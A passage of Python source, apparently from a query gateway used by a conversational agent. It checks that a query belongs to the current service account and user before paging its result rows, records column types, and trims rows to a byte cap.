        # not something a conversation should be able to pull results from.
        record = (await self._get(_path("queries", query_id))).json()
        if (
            str(record.get("user_id")) != self._service_account_id
            or record.get("on_behalf_of_id") != self._on_behalf_of_id
        ):
            raise GatewayError(
                "I can only page results of queries I ran in this conversation.", kind="denied"
            )
        page = await self._fetch_page(query_id, cursor=cursor, limit=min(limit, self._row_cap))
        page["query_id"] = query_id
        return page

    async def _fetch_page(self, query_id: str, *, cursor: str | None, limit: int) -> dict:
        params: dict[str, object] = {"limit": limit}
        if cursor is not None:
            params["cursor"] = cursor
        resp = await self._get(_path("queries", query_id, "rows"), params=params)
        data = resp.json()
        rows, truncated = self._cap_bytes(data.get("rows", []))
        page: dict[str, object] = {
            "columns": data.get("columns", []),
            "rows": rows,
            "total": data.get("total", len(rows)),
            "cursor": data.get("cursor"),
            "truncated": truncated or len(rows) < len(data.get("rows", [])),
        }
        # DECIMAL and the wide integers arrive as exact strings, so without the
        # types a count of "2" reads like text. Absent for an agent too old to
        # report them.
        if data.get("column_schema"):
            page["column_types"] = {c["name"]: c["type"] for c in data["column_schema"]}
        return page

    def _cap_bytes(self, rows: list) -> tuple[list, bool]:
        """Trim rows so the JSON-serialized sample stays under the byte cap."""
        kept: list[dict] = []
        size = 0
        for row in rows:
            size += len(json.dumps(row, default=str))
            if size > self._byte_cap and kept:
                return kept, True
            kept.append(row)
        return kept, False
